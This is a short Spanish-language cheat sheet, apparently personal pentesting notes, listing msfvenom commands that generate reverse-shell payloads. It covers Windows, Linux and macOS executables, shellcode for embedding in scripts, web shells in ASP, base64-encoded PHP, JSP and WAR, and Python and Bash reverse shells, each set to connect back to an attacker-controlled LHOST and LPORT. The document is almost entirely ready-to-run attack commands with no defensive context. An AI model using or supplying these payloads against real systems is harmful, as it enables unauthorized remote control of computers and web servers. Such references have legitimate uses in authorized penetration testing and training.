# Creación de shells con msfvenom
* Listar payloads

```
msfvenom -l payloads
```

### Payloads de binarios

* Windows

```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=X.X.X.X LPORT=YYYY -f exe > shell.exe
```

* Linux

```
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=X.X.X.X LPORT=YYYY -f elf > shell.elf
```

* Mac

```
msfvenom -p osx/x86/shell_reverse_tcp LHOST=X.X.X.X LPORT=YYYY -f macho > shell.macho
```

### Payloads de binarios ejecutable para el lenguaje de programación del script que estés desarrollando (copiar la salida y pegarla en tu script):

* Windows

```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=X.X.X.X LPORT=YYYY -f LENGUAJE-DE-TU-SCRIPT
```

* Linux

```
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=X.X.X.X LPORT=YYYY -f LENGUAJE-DE-TU-SCRIPT
```

* Mac

```
msfvenom -p osx/x86/shell_reverse_tcp LHOST=X.X.X.X LPORT=YYYY -f LENGUAJE-DE-TU-SCRIPT
```

### Web payloads

* Shell en ASP

```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=X.X.X.X LPORT=YYYY -f asp > shell.asp
```
* Shell en PHP (**IMPORTANTE**: Añadir en el archivo resultante `<?php` y `?>`)

```
msfvenom -p php/meterpreter/reverse_tcp LHOST=X.X.X.X LPORT=YYYY -e php/base64 -f raw > shell.php
```

* Shell en JSP

```
msfvenom -p java/jsp_shell_reverse_tcp LHOST=X.X.X.X LPORT=YYYY -f raw > shell.jsp
```

* Shell en WAR

```
msfvenom -p java/jsp_shell_reverse_tcp LHOST=X.X.X.X LPORT=YYYY -f war > shell.war
```


### Scripting

* Shell en Python

```
msfvenom -p cmd/unix/reverse_python LHOST=X.X.X.X LPORT=YYYY -f raw > shell.py
```

* Shell en Bash

```
msfvenom -p cmd/unix/reverse_bash LHOST=X.X.X.X LPORT=YYYY -f raw > shell.sh
```